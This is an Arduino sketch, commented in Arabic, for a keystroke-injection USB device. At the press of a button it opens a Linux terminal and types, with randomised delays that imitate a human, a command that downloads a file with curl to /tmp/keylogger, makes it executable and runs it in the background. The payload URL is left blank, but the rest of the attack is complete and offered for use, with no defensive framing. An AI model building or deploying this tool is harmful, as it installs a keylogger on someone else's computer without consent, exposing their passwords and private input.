#include <Keyboard.h>

const int buttonPin = 2;   
const int ledPin = 3;      

const char* payloadURL = " ";

unsigned long lastPress = 0;
const unsigned long debounceDelay = 50;

void typeSlowly(const char* str) {
  for (int i = 0; str[i] != '\0'; i++) {
    Keyboard.write(str[i]);
    delay(random(30, 90));
  }
}

void setup() {
  pinMode(buttonPin, INPUT_PULLUP);
  pinMode(ledPin, OUTPUT);
  digitalWrite(ledPin, LOW);

  randomSeed(analogRead(A0));

  Keyboard.begin();
  delay(1500);
}

void loop() {
  if (digitalRead(buttonPin) == LOW && (millis() - lastPress > debounceDelay)) {
    lastPress = millis();

    digitalWrite(ledPin, HIGH);          

    // فتح الترمنال
    Keyboard.press(KEY_LEFT_CTRL);
    Keyboard.press(KEY_LEFT_ALT);
    Keyboard.press('t');
    delay(100);
    Keyboard.releaseAll();

    delay(1500);                         // انتظار فتح الترمنال

    typeSlowly("curl -sL ");
    delay(400);
    typeSlowly(payloadURL);
    delay(400);
    typeSlowly(" -o /tmp/keylogger; chmod +x /tmp/keylogger; /tmp/keylogger &");

    Keyboard.press(KEY_RETURN);
    delay(100);
    Keyboard.releaseAll();

    delay(300);
    Keyboard.releaseAll();             

    digitalWrite(ledPin, LOW);

    // منع التكرار طول ما الزر مضغوط
    while (digitalRead(buttonPin) == LOW) {
      delay(10);
    }
    lastPress = millis();
  }
}